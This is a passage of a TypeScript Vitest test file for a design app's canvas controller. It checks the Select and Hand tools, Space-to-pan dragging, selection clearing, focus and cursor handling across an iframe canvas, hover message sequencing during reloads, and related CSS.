  const frameReply = { rect: { x: 0, y: 20, width: 10, height: 10 }, tag: "section", frame: { id: "hero" }, frameIndex: 1, path: [{ label: "hero", selector: '[data-doan-frame="hero"]' }] };

  it("starts in Select with no drag layer", () => {
    const h = harness();
    try {
      expect(h.state().tool).toBe("select");
      expect(shown(h)).toBe(false);
    } finally { h.controller.dispose(); }
  });

  it("H raises the drag layer; V and Esc go back to Select", () => {
    const h = harness();
    try {
      expect(press(h, "KeyH").defaultPrevented).toBe(true);
      expect(h.state().tool).toBe("hand");
      expect(shown(h)).toBe(true);
      press(h, "KeyV");
      expect(h.state().tool).toBe("select");
      expect(shown(h)).toBe(false);
      press(h, "KeyH");
      press(h, "Escape");
      expect(h.state().tool).toBe("select");
      expect(shown(h)).toBe(false);
      press(h, "KeyV");
      expect(h.state().tool).toBe("select");
    } finally { h.controller.dispose(); }
  });

  it("the toolbar's Select and Hand set the tool", () => {
    const h = harness();
    try {
      h.controller.setTool("hand");
      expect(h.state().tool).toBe("hand");
      expect(shown(h)).toBe(true);
      h.controller.setTool("select");
      expect(h.state().tool).toBe("select");
      expect(shown(h)).toBe(false);
    } finally { h.controller.dispose(); }
  });

  // In Hand only the Frames drawer selects.
  it("Esc in Hand turns Hand off before it clears a frame the drawer selected", () => {
    const h = harness();
    try {
      press(h, "KeyH");
      h.controller.selectFrame(1, "hero");
      h.select(1, { target: frameReply });
      expect(h.state()).toMatchObject({ tool: "hand", selection: expect.objectContaining({ tag: "section" }) });
      press(h, "Escape");
      expect(h.state()).toMatchObject({ tool: "select", selection: expect.objectContaining({ tag: "section" }) });
      press(h, "Escape");
      stepAnswer(h);
      expect(h.state().selection).toBeNull();
    } finally { h.controller.dispose(); }
  });

  it("Esc in a text field does not turn Hand off, and V and H there do nothing", () => {
    const h = harness();
    try {
      const field = { tagName: "TEXTAREA", isContentEditable: false };
      press(h, "KeyH");
      h.controller.selectFrame(1, "hero");
      h.select(1, { target: frameReply });
      press(h, "Escape", { target: field });
      expect(h.state()).toMatchObject({ tool: "hand", selection: expect.objectContaining({ tag: "section" }) });
      expect(press(h, "KeyV", { target: field }).defaultPrevented).toBe(false);
      expect(h.state().tool).toBe("hand");
    } finally { h.controller.dispose(); }
  });

  // Switching to Hand drops the selection; a held Space does not.
  const clears = (h: H) => posted(h).filter(m => m.type === "clear");
  const cleared = (h: H) => {
    expect(h.state()).toMatchObject({ tool: "hand", selection: null, notice: "" });
    expect(h.send).toHaveBeenLastCalledWith([]);
    expect(h.markOf("selected")?.hidden).toBe(true);
  };

  it("H clears the selection, tells main and the canvas, and shows no notice", () => {
    const h = harness();
    try {
      h.select(1);
      press(h, "KeyH");
      cleared(h);
      expect(clears(h)).toEqual([{ type: "clear", seq: 2 }]);
    } finally { h.controller.dispose(); }
  });

  it("the toolbar's Hand clears the selection the same way", () => {
    const h = harness();
    try {
      h.select(1);
      h.controller.setTool("hand");
      cleared(h);
      expect(clears(h)).toEqual([{ type: "clear", seq: 2 }]);
    } finally { h.controller.dispose(); }
  });

  it("Hand without a selection sends no clear and does not tell main", () => {
    const h = harness();
    try {
      press(h, "KeyH");
      expect(h.state().tool).toBe("hand");
      expect(clears(h)).toEqual([]);
      expect(h.send).not.toHaveBeenCalled();
    } finally { h.controller.dispose(); }
  });

  it("a held Space keeps the selection, through a drag too", () => {
    const h = harness();
    try {
      h.select(1);
      press(h, "Space");
      pointer(h, "pointerdown", { clientX: 10, clientY: 10 });
      pointer(h, "pointermove", { clientX: 20, clientY: 10 });
      pointer(h, "pointerup");
      release(h, "Space");
      expect(h.state()).toMatchObject({ tool: "select", selection: expect.objectContaining({ tag: "span" }) });
      expect(h.markOf("selected")?.hidden).toBe(false);
      expect(clears(h)).toEqual([]);
      expect(h.send).toHaveBeenCalledTimes(1);
    } finally { h.controller.dispose(); }
  });

  it("H pressed during a Space drag clears once the drag ends and Hand applies", () => {
    const h = harness();
    try {
      h.select(1);
      press(h, "Space");
      pointer(h, "pointerdown", { clientX: 10, clientY: 10 });
      press(h, "KeyH");
      expect(h.state()).toMatchObject({ tool: "select", selection: expect.objectContaining({ tag: "span" }) });
      expect(clears(h)).toEqual([]);
      release(h, "Space");
      pointer(h, "pointerup");
      cleared(h);
      expect(clears(h)).toEqual([{ type: "clear", seq: 2 }]);
    } finally { h.controller.dispose(); }
  });

  it("a select the canvas sent before H does not bring a selection back", () => {
    const h = harness();
    try {
      h.select(1);
      press(h, "KeyH");
      h.select(1, { target: { ...h.target, tag: "em" } });
      h.layout({ seq: 1, selectedRects: [h.target.rect] });
      cleared(h);
    } finally { h.controller.dispose(); }
  });

  it("going back to Select by V, the toolbar or Esc brings no selection back", () => {
    for (const back of [(h: H) => press(h, "KeyV"), (h: H) => h.controller.setTool("select"), (h: H) => press(h, "Escape")]) {
      const h = harness();
      try {
        h.select(1);
        press(h, "KeyH");
        back(h);
        expect(h.state()).toMatchObject({ tool: "select", selection: null });
        expect(clears(h)).toHaveLength(1);
      } finally { h.controller.dispose(); }
    }
  });

  it("a saved Hand applied at launch clears a selection made before the read", () => {
    const h = harness();
    try {
      h.select(1);
      h.controller.restoreTool("hand");
      cleared(h);
    } finally { h.controller.dispose(); }
  });

  it("V and H do nothing off the canvas page or with a modifier", () => {
    const h = harness();
    try {
      press(h, "KeyH", { metaKey: true });
      expect(h.state().tool).toBe("select");
      h.controller.setCanvasPage(false);
      press(h, "KeyH");
      expect(h.state().tool).toBe("select");
      h.controller.setCanvasPage(true);
      press(h, "KeyH");
      expect(h.state().tool).toBe("hand");
    } finally { h.controller.dispose(); }
  });

  it("a pick hides the layer and keeps the tool; its end comes back to Hand", () => {
    const h = harness();
    try {
      press(h, "KeyH");
      expect(h.controller.pick()).toBe(true);
      expect(h.state()).toMatchObject({ tool: "hand", picking: true });
      expect(shown(h)).toBe(false);
      h.controller.cancelPick();
      expect(h.state()).toMatchObject({ tool: "hand", picking: false });
      expect(shown(h)).toBe(true);
    } finally { h.controller.dispose(); }
  });

  it("ignores V, H and Space while picking, from the app and from the canvas", () => {
    const h = harness();
    try {
      h.controller.pick();
      press(h, "KeyH");
      canvasKey(h, "H");
      expect(h.state().tool).toBe("select");
      press(h, "Space");
      expect(shown(h)).toBe(false);
      h.controller.cancelPick();
      press(h, "KeyH");
      h.controller.pick();
      press(h, "KeyV");
      canvasKey(h, "V");
      expect(h.state()).toMatchObject({ tool: "hand", picking: true });
    } finally { h.controller.dispose(); }
  });

  it("the toolbar's Select or Hand while picking cancels the pick, then switches to that tool", () => {
    const h = harness();
    try {
      const ended: unknown[] = [];
      h.controller.onPicked(result => ended.push(result));
      h.controller.pick();
      h.controller.setTool("hand");
      expect(h.state()).toMatchObject({ tool: "hand", picking: false });
      expect(ended).toEqual([{ kind: "cancelled" }]);
      expect(shown(h)).toBe(true);
      h.controller.pick();
      h.controller.setTool("hand");
      expect(h.state()).toMatchObject({ tool: "hand", picking: false });
      expect(ended).toEqual([{ kind: "cancelled" }, { kind: "cancelled" }]);
    } finally { h.controller.dispose(); }
  });

  it("takes V, H and Esc forwarded by a focused canvas", () => {
    const h = harness();
    try {
      canvasKey(h, "H");
      expect(h.state().tool).toBe("hand");
      canvasKey(h, "Escape");
      expect(h.state().tool).toBe("select");
      canvasKey(h, "H");
      canvasKey(h, "V");
      expect(h.state().tool).toBe("select");
    } finally { h.controller.dispose(); }
  });

  it("Space held in Select raises the layer at once and its release lowers it; Hand keeps the layer", () => {
    const h = harness();
    try {
      expect(press(h, "Space").defaultPrevented).toBe(true);
      expect(shown(h)).toBe(true);
      expect(h.state().tool).toBe("select");
      expect(release(h, "Space").defaultPrevented).toBe(true);
      expect(shown(h)).toBe(false);
      press(h, "KeyH");
      press(h, "Space");
      release(h, "Space");
      expect(h.state().tool).toBe("hand");
      expect(shown(h)).toBe(true);
    } finally { h.controller.dispose(); }
  });

  it("Space on a focused control is the control's; its release there still lowers a held Space", () => {
    const h = harness();
    try {
      const button = { tagName: "BUTTON", isContentEditable: false, getAttribute: () => null, hasAttribute: () => false };
      const space = press(h, "Space", { target: button });
      expect(space.defaultPrevented).toBe(false);
      expect(shown(h)).toBe(false);
      expect(release(h, "Space", { target: button }).defaultPrevented).toBe(false);
      press(h, "Space");
      release(h, "Space", { target: { tagName: "TEXTAREA", isContentEditable: false } });
      expect(shown(h)).toBe(false);
    } finally { h.controller.dispose(); }
  });

  // A canvas can post its own key messages; a forged ⇧Space must not open and activate the prototype window.
  it("⇧Space from the canvas plays only while its iframe has focus in a focused window", () => {
    const h = harness();
    try {
      const play = vi.fn();
      h.controller.playKey = play;
      canvasKey(h, "ShiftSpace");
      expect(play).not.toHaveBeenCalled();
      h.doc.activeElement = h.current();
      h.doc.hasFocus = () => false;
      canvasKey(h, "ShiftSpace");
      expect(play).not.toHaveBeenCalled();
      h.doc.hasFocus = () => true;
      canvasKey(h, "ShiftSpace");
      expect(play).toHaveBeenCalledOnce();
      expect(shown(h)).toBe(false);
    } finally { h.controller.dispose(); }
  });

  it("Space down from the canvas counts only while its iframe has focus; Space up always counts", () => {
    const h = harness();
    try {
      canvasKey(h, "Space", { down: true });
      expect(shown(h)).toBe(false);
      h.doc.activeElement = h.current();
      canvasKey(h, "Space", { down: true });
      expect(shown(h)).toBe(true);
      h.doc.activeElement = null;
      canvasKey(h, "Space", { down: false });
      expect(shown(h)).toBe(false);
      press(h, "Space");
      canvasKey(h, "Space", { down: false });
      expect(shown(h)).toBe(false);
    } finally { h.controller.dispose(); }
  });

  it("the app window losing focus releases Space; focus moving into the canvas does not", () => {
    const h = harness();
    try {
      press(h, "Space");
      h.host.dispatchEvent(new Event("blur"));
      expect(shown(h)).toBe(true);
      h.doc.hasFocus = () => false;
      h.host.dispatchEvent(new Event("blur"));
      expect(shown(h)).toBe(false);
      h.doc.hasFocus = () => true;
      press(h, "Space");
      h.controller.setWorkspaceActive(false);
      expect(shown(h)).toBe(false);
    } finally { h.controller.dispose(); }
  });

  it("sends hover-leave and hides the hover when the layer appears, keeping the selection mark", () => {
    const h = harness();
    try {
      h.select(1);
      h.receive({ type: "hover", seq: 0, rect: { x: 0, y: 0, width: 4, height: 4 } });
      expect(h.markOf("hover")?.hidden).toBe(false);
      press(h, "Space");
      expect(posted(h).at(-1)).toMatchObject({ type: "hover-leave" });
      expect(h.markOf("hover")?.hidden).toBe(true);
      expect(h.markOf("selected")?.hidden).toBe(false);
      // A hover the canvas sent before it lost the pointer is not drawn under the layer.
      h.receive({ type: "hover", seq: 5, rect: { x: 0, y: 0, width: 4, height: 4 } });
      expect(h.markOf("hover")?.hidden).toBe(true);
    } finally { h.controller.dispose(); }
  });

  it("keeps Hand across the Overview and an empty state", () => {
    const h = harness();
    try {
      press(h, "KeyH");
      h.controller.showOverview();
      expect(h.state().tool).toBe("hand");
      expect(shown(h)).toBe(false);
      h.controller.openCanvas("/repo", h.other);
      expect(h.state().tool).toBe("hand");
      h.layout({ href: h.other.url });
      expect(shown(h)).toBe(true);
    } finally { h.controller.dispose(); }
  });

  it("has no layer while the board is not drawn: loading, failed, no width, unlisted", () => {
    vi.useFakeTimers();
    const h = harness();
    try {
      press(h, "KeyH");
      h.controller.openCanvas("/repo", h.other);
      expect(h.state()).toMatchObject({ status: "loading", tool: "hand" });
      expect(shown(h)).toBe(false);
      press(h, "Space");
      expect(shown(h)).toBe(false);
      release(h, "Space");
      vi.advanceTimersByTime(FIRST_LAYOUT_TIMEOUT_MS);
      expect(h.state()).toMatchObject({ status: "failed", tool: "hand" });
      expect(shown(h)).toBe(false);
      h.controller.command("reload");
      h.layout({ href: h.other.url, document: "doc2" });
      expect(shown(h)).toBe(true);
      h.controller.command("reload");
      h.layout({ href: "http://localhost/t/k/f/.doan/canvases/unlisted.html", document: "doc3" });
      expect(h.state().unlisted).toBe(true);
      expect(shown(h)).toBe(false);
      const { width: _width, ...noWidth } = h.other;
      h.controller.updateEntries([{ path: "/repo", kind: "list", servedRev: 2, canvases: [h.row, noWidth] }]);
      expect(h.state()).toMatchObject({ status: "noWidth", tool: "hand" });
      expect(shown(h)).toBe(false);
    } finally { h.controller.dispose(); }
  });

  it("a drag pans by each pointermove's increment, whatever the zoom, and does not select", () => {
    const h = harness();
    try {
      press(h, "KeyH");
      h.controller.zoomTo(2);
      const [x0, y0] = translate(h);
      const down = pointer(h, "pointerdown", { clientX: 100, clientY: 100 });
      expect(down.defaultPrevented).toBe(true);
      expect(h.layer.captured.has(1)).toBe(true);
      offText(h);
      expect(grabbing(h)).toBe(true);
      pointer(h, "pointermove", { clientX: 130, clientY: 90 });
      expect(translate(h)).toEqual([x0! + 30, y0! - 10]);
      // A zoom during the drag stays: the next move adds only its own travel.
      h.controller.zoomTo(1);
      const [x1, y1] = translate(h);
      pointer(h, "pointermove", { clientX: 135, clientY: 95 });
      expect(translate(h)).toEqual([x1! + 5, y1! + 5]);
      pointer(h, "pointerup", { clientX: 135, clientY: 95 });
      expect(grabbing(h)).toBe(false);
      expect(h.layer.captured.has(1)).toBe(false);
      pointer(h, "pointermove", { clientX: 200, clientY: 200 });
      expect(translate(h)).toEqual([x1! + 5, y1! + 5]);
      expect(posted(h).some(message => message.type === "select-anchor" || message.type === "clear")).toBe(false);
    } finally { h.controller.dispose(); }
  });

  it("only the primary button drags; the others do nothing", () => {
    const h = harness();
    try {
      press(h, "KeyH");
      const before = h.board.style.transform;
      pointer(h, "pointerdown", { button: 2, clientX: 0, clientY: 0 });
      pointer(h, "pointermove", { clientX: 50, clientY: 50 });
      expect(h.board.style.transform).toBe(before);
      expect(grabbing(h)).toBe(false);
    } finally { h.controller.dispose(); }
  });

  it.each(["pointercancel", "lostpointercapture"])("%s ends a drag and the grabbing cursor", (type) => {
    const h = harness();
    try {
      press(h, "KeyH");
      pointer(h, "pointerdown", { clientX: 10, clientY: 10 });
      offText(h);
      expect(grabbing(h)).toBe(true);
      pointer(h, type);
      expect(grabbing(h)).toBe(false);
      const before = h.board.style.transform;
      pointer(h, "pointermove", { clientX: 60, clientY: 60 });
      expect(h.board.style.transform).toBe(before);
      expect(shown(h)).toBe(true);
    } finally { h.controller.dispose(); }
  });

  it("a canvas switch ends a drag, and the board coming back does not resume it", () => {
    const h = harness();
    try {
      press(h, "KeyH");
      pointer(h, "pointerdown", { clientX: 10, clientY: 10 });
      expect(h.layer.captured.size).toBe(1);
      h.controller.openCanvas("/repo", h.other);
      expect(grabbing(h)).toBe(false);
      expect(h.layer.captured.size).toBe(0);
      h.layout({ href: h.other.url });
      const before = h.board.style.transform;
      pointer(h, "pointermove", { clientX: 60, clientY: 60 });
      expect(h.board.style.transform).toBe(before);
    } finally { h.controller.dispose(); }
  });

  it("Space released and V pressed during a drag apply after pointerup", () => {
    const h = harness();
    try {
      press(h, "Space");
      pointer(h, "pointerdown", { clientX: 10, clientY: 10 });
      release(h, "Space");
      expect(shown(h)).toBe(true);
      pointer(h, "pointermove", { clientX: 20, clientY: 10 });
      expect(grabbing(h)).toBe(true);
      pointer(h, "pointerup");
      expect(shown(h)).toBe(false);
      press(h, "KeyH");
      pointer(h, "pointerdown", { clientX: 10, clientY: 10 });
      press(h, "KeyV");
      expect(h.state().tool).toBe("hand");
      expect(shown(h)).toBe(true);
      pointer(h, "pointerup");
      expect(h.state().tool).toBe("select");
      expect(shown(h)).toBe(false);
    } finally { h.controller.dispose(); }
  });

  it("a drag in Hand moves focus to the canvas area; one with Space held leaves focus where it is", () => {
    const h = harness();
    try {
      press(h, "KeyH");
      pointer(h, "pointerdown");
      pointer(h, "pointerup");
      expect(h.viewport.focus).toHaveBeenCalledExactlyOnceWith(CLICK_FOCUS);
      h.viewport.focus.mockClear();
      press(h, "KeyV");
      press(h, "Space");
      pointer(h, "pointerdown");
      expect(h.viewport.focus).not.toHaveBeenCalled();
    } finally { h.controller.dispose(); }
  });

  // A canvas can post a click message on its own and the app sees no pointer event over the
  // out-of-process iframe, so main reads the OS cursor.
  const flush = async () => { for (let i = 0; i < 4; i++) await Promise.resolve(); };

  it("a canvas click moves focus to the area when main puts the cursor over it, a margin click too, but not while picking", async () => {
    const h = harness();
    try {
      h.select(1);
      await flush();
      expect(h.pointer).toHaveBeenCalledTimes(1);
      expect(h.viewport.focus).toHaveBeenCalledExactlyOnceWith(CLICK_FOCUS);
      h.receive({ type: "clear", seq: 2 });
      await flush();
      expect(h.viewport.focus).toHaveBeenCalledTimes(2);
      h.viewport.dispatchEvent(Object.assign(new Event("click"), { button: 0 }));
      expect(h.viewport.focus).toHaveBeenCalledTimes(3);
      expect(h.viewport.focus.mock.calls.every(call => JSON.stringify(call) === JSON.stringify([CLICK_FOCUS]))).toBe(true);
      h.viewport.focus.mockClear();
      h.pointer.mockClear();
      h.controller.pick();
      h.viewport.dispatchEvent(Object.assign(new Event("click"), { button: 0 }));
      h.select(3);
      await flush();
      expect(h.pointer).not.toHaveBeenCalled();
      expect(h.viewport.focus).not.toHaveBeenCalled();
    } finally { h.controller.dispose(); }
  });

  it("a selection message does not move focus when main puts the cursor outside the canvas area, nor for a command's reply", async () => {
    const h = harness();
    try {
      let seq = 0;
      for (const at of [{ x: 900, y: 300 }, { x: 400, y: -1 }, { x: 800, y: 300 }, null]) {
        h.cursor.at = at;
        h.select(++seq);
        h.receive({ type: "clear", seq: ++seq });
        await flush();
      }
      expect(h.pointer).toHaveBeenCalledTimes(8);
      expect(h.viewport.focus).not.toHaveBeenCalled();
    } finally { h.controller.dispose(); }
    // A renderer command's answer is not a click, even with the cursor on the canvas: main is not even asked.
    const h2 = harness();
    try {
      const h = h2;
      h.controller.selectFrame(1, "hero");
      h.select(1, { target: frameReply });
      h.controller.command("reload");
      h.layout();
      h.select(1, { answer: "select-anchor" });
      await flush();
      expect(h.state().selection?.element?.doanId).toBe("cta");
      // Main is asked once, by the reload's own hover re-find under a resting pointer, never as a click's focus check.
      expect(h.pointer).toHaveBeenCalledOnce();
      expect(h.viewport.focus).not.toHaveBeenCalled();
    } finally { h2.controller.dispose(); }
  });

  it("does not move focus when main fails or answers late, when focus moved meanwhile, or when a pick or a newer click came first", async () => {
    vi.useFakeTimers();
    const h = harness();
    try {
      const logged = vi.spyOn(console, "error").mockImplementation(() => {});
      h.pointer.mockRejectedValueOnce(new Error("ipc"));
      h.select(1);
      await flush();
      expect(h.viewport.focus).not.toHaveBeenCalled();
      expect(logged).toHaveBeenCalledWith("pointer:get failed", expect.any(Error));
      logged.mockRestore();
      // Late: the cursor it reports is not where the click was any more.
      let answer: (point: { x: number; y: number }) => void = () => {};
      h.pointer.mockImplementationOnce(() => new Promise(resolve => { answer = resolve; }));
      h.select(2);
      vi.advanceTimersByTime(1000);
      answer({ x: 400, y: 300 });
      await flush();
      expect(h.viewport.focus).not.toHaveBeenCalled();
      // Focus moved (the person clicked the composer) before main answered.
      h.pointer.mockImplementationOnce(() => new Promise(resolve => { answer = resolve; }));
      h.select(3);
      h.doc.activeElement = { tagName: "DIV" };
      answer({ x: 400, y: 300 });
      await flush();
      expect(h.viewport.focus).not.toHaveBeenCalled();
      h.pointer.mockImplementationOnce(() => new Promise(resolve => { answer = resolve; }));
      h.select(4);
      h.controller.pick();
      answer({ x: 400, y: 300 });
      await flush();
      expect(h.viewport.focus).not.toHaveBeenCalled();
      h.controller.cancelPick();
      const answers: ((point: { x: number; y: number } | null) => void)[] = [];
      h.pointer.mockImplementation(() => new Promise(resolve => { answers.push(resolve); }));
      h.select(5);
      h.select(6);
      answers[0]!({ x: 400, y: 300 });
      await flush();
      expect(h.viewport.focus).not.toHaveBeenCalled();
      answers[1]!({ x: 400, y: 300 });
      await flush();
      expect(h.viewport.focus).toHaveBeenCalledTimes(1);
    } finally { h.controller.dispose(); vi.useRealTimers(); }
  });

  // A click can win the race with a command still on its way and take that command's seq.
  it("a click at the seq of a command in flight still moves focus", async () => {
    const h = harness();
    try {
      h.controller.selectFrame(1, "hero");
      h.receive({ type: "clear", seq: 1 });
      await flush();
      expect(h.viewport.focus).toHaveBeenCalledTimes(1);
      h.controller.selectFrame(1, "hero");
      h.select(2);
      await flush();
      expect(h.viewport.focus).toHaveBeenCalledTimes(2);
      // The drawer's frame, answered at its own seq, is still the command's reply.
      h.controller.selectFrame(1, "hero");
      h.select(3, { target: frameReply });
      await flush();
      expect(h.viewport.focus).toHaveBeenCalledTimes(2);
    } finally { h.controller.dispose(); }
  });

  // A held Space belongs to the board that took it; the next document or board starts without it.
  it("a held Space ends with its document: a reload, a canvas switch and a close", () => {
    const h = harness();
    try {
      press(h, "Space");
      expect(shown(h)).toBe(true);
      h.controller.command("reload");
      expect(shown(h)).toBe(false);
      h.layout({ document: "doc2" });
      expect(shown(h)).toBe(false);
      press(h, "Space");
      h.controller.openCanvas("/repo", h.other);
      h.layout({ href: h.other.url, document: "doc3" });
      expect(shown(h)).toBe(false);
      press(h, "Space");
      h.controller.updateEntries([{ path: "/repo", kind: "list", servedRev: 2, canvases: [h.row] }]);
      expect(h.state().open).toBeNull();
      h.controller.openCanvas("/repo", h.row);
      h.layout({ document: "doc4" });
      expect(shown(h)).toBe(false);
      expect(h.state().tool).toBe("select");
    } finally { h.controller.dispose(); }
  });

  // The canvas's own location.reload() keeps the iframe and only sends a layout from a new document.
  it("a held Space and a drag end when the canvas replaces its own document; the tool stays", () => {
    const h = harness();
    try {
      press(h, "Space");
      expect(shown(h)).toBe(true);
      h.layout({ document: "doc2" });
      expect(shown(h)).toBe(false);
      press(h, "Space");
      expect(shown(h)).toBe(true);
      release(h, "Space");
      press(h, "KeyH");
      pointer(h, "pointerdown", { clientX: 10, clientY: 10 });
      h.receive({ type: "text-hit", document: "doc2", probe: posted(h).filter(m => m.type === "text-press").at(-1)!.probe, hit: false });
      expect(grabbing(h)).toBe(true);
      h.layout({ document: "doc3" });
      expect(grabbing(h)).toBe(false);
      expect(h.layer.captured.size).toBe(0);
      expect(h.state().tool).toBe("hand");
      expect(shown(h)).toBe(true);
    } finally { h.controller.dispose(); }
  });

  // A resting pointer keeps the cursor the canvas last set until it moves,
  // so the canvas shows the hand itself while the layer is up.
  describe("the canvas's hand cursor", () => {
    const hands = (h: H) => posted(h).filter(m => m.type === "hover-hand").map(m => m.hand);

    it("follows a held Space, ahead of the hover-leave the layer sends", () => {
      const h = harness();
      try {
        press(h, "Space");
        const sent = posted(h);
        expect(sent.slice(-2)).toEqual([{ type: "hover-hand", hand: true, seq: 1 }, { type: "hover-leave", seq: 2 }]);
        press(h, "Space", { repeat: true });
        pointer(h, "pointerdown", { clientX: 10, clientY: 10 });
        pointer(h, "pointerup");
        expect(hands(h)).toEqual([true]);
        release(h, "Space");
        expect(hands(h)).toEqual([true, false]);
      } finally { h.controller.dispose(); }
    });

    it("follows Hand chosen by key and by the toolbar, and Esc back to Select", () => {
      const h = harness();
      try {
        press(h, "KeyH");
        expect(hands(h)).toEqual([true]);
        press(h, "Space");
        release(h, "Space");
        expect(hands(h)).toEqual([true]);
        press(h, "KeyV");
        expect(hands(h)).toEqual([true, false]);
        h.controller.setTool("hand");
        press(h, "Escape");
        expect(hands(h)).toEqual([true, false, true, false]);
      } finally { h.controller.dispose(); }
    });

    it("tells a document the canvas replaced itself with, while Hand keeps the layer up", () => {
      const h = harness();
      try {
        press(h, "KeyH");
        h.layout({ document: "doc2" });
        expect(hands(h)).toEqual([true, true]);
        h.layout({ document: "doc2" });
        expect(hands(h)).toEqual([true, true]);
      } finally { h.controller.dispose(); }
    });

    // The other way round: after the pointer moved over the layer, the app document holds the cursor, and once the
    // layer is down Chromium recomputes it over the iframe only when the iframe's own cursor value changes.
    it("each lowering of the layer changes the iframe's cursor value, which raising it leaves alone", () => {
      const h = harness();
      try {
        const cursor = () => h.current().style.cursor;
        const frames = () => { h.nextFrame(); h.nextFrame(); };
        const start = cursor();
        press(h, "Space");
        frames();
        expect(cursor()).toBe(start);
        release(h, "Space");
        // The change waits until a frame without the layer has been drawn.
        h.nextFrame();
        expect(cursor()).toBe(start);
        h.nextFrame();
        // The iframe's computed cursor starts as auto, so the first change must be to another value.
        const first = cursor();
        expect(first).toBe("default");
        press(h, "KeyH");
        frames();
        expect(cursor()).toBe(first);
        press(h, "KeyV");
        frames();
        const second = cursor();
        expect(second).toBe("auto");
        release(h, "Space");
        frames();
        expect(cursor()).toBe(second);
      } finally { h.controller.dispose(); }
    });

    // The hover channel's seq: a command a loading iframe never hears would put the app ahead of the new document,
    // and every hover it then sends would be dropped as old.
    it("a held Space that ends with a canvas switch sends nothing the loading iframe cannot hear, so its hover still shows", () => {
      const h = harness();
      try {
        press(h, "Space");
        h.controller.openCanvas("/repo", h.other);
        expect(posted(h)).toEqual([]);
        h.layout({ href: h.other.url, document: "doc2" });
        h.receive({ href: h.other.url, type: "hover", seq: 0, rect: { x: 0, y: 0, width: 4, height: 4 } });
        expect(h.markOf("hover")?.hidden).toBe(false);
      } finally { h.controller.dispose(); }
    });

    it("is not sent in Select without Space", () => {
      const h = harness();
      try {
        h.layout({ document: "doc2" });
        expect(hands(h)).toEqual([]);
      } finally { h.controller.dispose(); }
    });

    // The new document starts its hover seq at 0, so the resend must follow the app's own reset to 0.
    it("tells a document at another href the canvas navigated to at the seq that document starts from", () => {
      const h = harness();
      try {
        press(h, "KeyH");
        h.layout({ href: h.other.url, document: "doc2" });
        expect(posted(h).filter(m => m.type === "hover-hand").at(-1)).toEqual({ type: "hover-hand", hand: true, seq: 1 });
        press(h, "KeyV");
        expect(posted(h).at(-1)).toEqual({ type: "hover-hand", hand: false, seq: 2 });
      } finally { h.controller.dispose(); }
    });
  });

  // A reloading iframe cannot hear the hover channel, so what changed meanwhile goes to the new document at its first
  // layout, from seq 1, and the hovers it then sends still show.
  describe("the hover channel while a reload loads", () => {
    const hoverAt = (h: H, seq: number) => h.receive({ type: "hover", seq, rect: { x: 0, y: 0, width: 4, height: 4 } });

    // Hand's layer and a held ⌥ hide the hover mark, so those cases look once they are over. A held Space ends with
    // the document, so it leaves nothing to resend.
    it.each<[string, (h: H) => void, Record<string, unknown>[], (h: H) => void]>([
      ["⌘", h => press(h, "MetaLeft", { key: "Meta" }), [{ type: "hover-meta", meta: true, seq: 1 }], () => {}],
      ["⌥", h => press(h, "AltLeft", { key: "Alt" }), [{ type: "hover-alt", alt: true, seq: 1 }], h => release(h, "AltLeft", { key: "Alt" })],
      ["H", h => press(h, "KeyH"), [{ type: "hover-hand", hand: true, seq: 1 }], h => press(h, "KeyV")],
      ["Space", h => press(h, "Space"), [], () => {}],
    ])("%s pressed while it loads", (_name, act, resent, settle) => {
      const h = harness();
      try {
        h.controller.command("reload");
        act(h);
        expect(posted(h)).toEqual([]);
        h.layout({ document: "doc2" });
        expect(posted(h).filter(m => String(m.type).startsWith("hover-"))).toEqual(resent);
        hoverAt(h, resent.length);
        settle(h);
        expect(h.markOf("hover")?.hidden).toBe(false);
      } finally { h.controller.dispose(); }
    });

    it("a key pressed and released while it loads leaves nothing to resend", () => {
      const h = harness();
      try {
        h.controller.command("reload");
        press(h, "MetaLeft", { key: "Meta" });
        release(h, "MetaLeft", { key: "Meta" });
        h.layout({ document: "doc2" });
        expect(posted(h).filter(m => String(m.type).startsWith("hover-"))).toEqual([]);
        hoverAt(h, 0);
        expect(h.markOf("hover")?.hidden).toBe(false);
      } finally { h.controller.dispose(); }
    });
  });

  // The iframe's load event forgets the anchor document, so only a new token counts.
  it("a held Space and a drag survive the iframe's load event and a later layout from the same document", () => {
    const h = harness();
    try {
      press(h, "Space");
      pointer(h, "pointerdown", { clientX: 10, clientY: 10 });
      h.current().dispatchEvent(new Event("load"));
      h.layout({ document: "doc" });
      expect(shown(h)).toBe(true);
      expect(grabbing(h)).toBe(true);
    } finally { h.controller.dispose(); }
  });

  it("a Space pressed before the board is drawn does nothing once it loads, until Space is pressed again", () => {
    const h = harness();
    try {
      h.controller.openCanvas("/repo", h.other);
      expect(press(h, "Space").defaultPrevented).toBe(false);
      h.layout({ href: h.other.url, document: "doc2" });
      expect(shown(h)).toBe(false);
      press(h, "Space");
      expect(shown(h)).toBe(true);
      release(h, "Space");
      press(h, "KeyH");
      h.controller.command("reload");
      h.layout({ href: h.other.url, document: "doc3" });
      expect(shown(h)).toBe(true);
    } finally { h.controller.dispose(); }
  });

  it("a saved tool applies until the person chooses one", () => {
    const h = harness();
    try {
      h.controller.restoreTool("hand");
      expect(h.state().tool).toBe("hand");
      expect(shown(h)).toBe(true);
    } finally { h.controller.dispose(); }
    const chosen = harness();
    try {
      press(chosen, "KeyH");
      press(chosen, "KeyV");
      chosen.controller.restoreTool("hand");
      expect(chosen.state().tool).toBe("select");
    } finally { chosen.controller.dispose(); }
  });
});

it("styles the drag layer between the board and the canvas chrome, and drops the picking hint's own key rule", async () => {
  const { readFileSync } = await import("node:fs");
  const css = readFileSync(new URL("./styles.css", import.meta.url), "utf8");
  expect(css).toMatch(/\.drag-layer \{[^}]*position: absolute;[^}]*inset: 0;[^}]*z-index: 0;[^}]*cursor: grab;/);
  expect(css).toMatch(/\.drag-layer\[data-grabbing\] \{[^}]*cursor: grabbing;/);
  expect(css).not.toMatch(/\.doan-picking-esc/);
  const controls = readFileSync(new URL("./ds/controls.css", import.meta.url), "utf8");
  expect(controls).toMatch(/\.doan-kbd\[data-ui-variant="on-prominent"\] \{[^}]*background: color-mix\(in srgb, currentColor 16%, transparent\);[^}]*color: inherit;[^}]*box-shadow: none;/);
  expect(controls).toMatch(/\.doan-kbd\[data-ui-size="sm"\] \{[^}]*padding: 0 var\(--space-1h\);[^}]*font-size: var\(--type-caption-size\);/);
});

// The jump highlight takes the working-frame marker's look (a masked ::before, so the 12px point keeps its circle) and
// keeps its own fade; each media fallback keeps a visible edge.
it("styles the jump highlight as the working-frame marker's travelling line and breathing glow, without a ring, and its fallbacks", async () => {
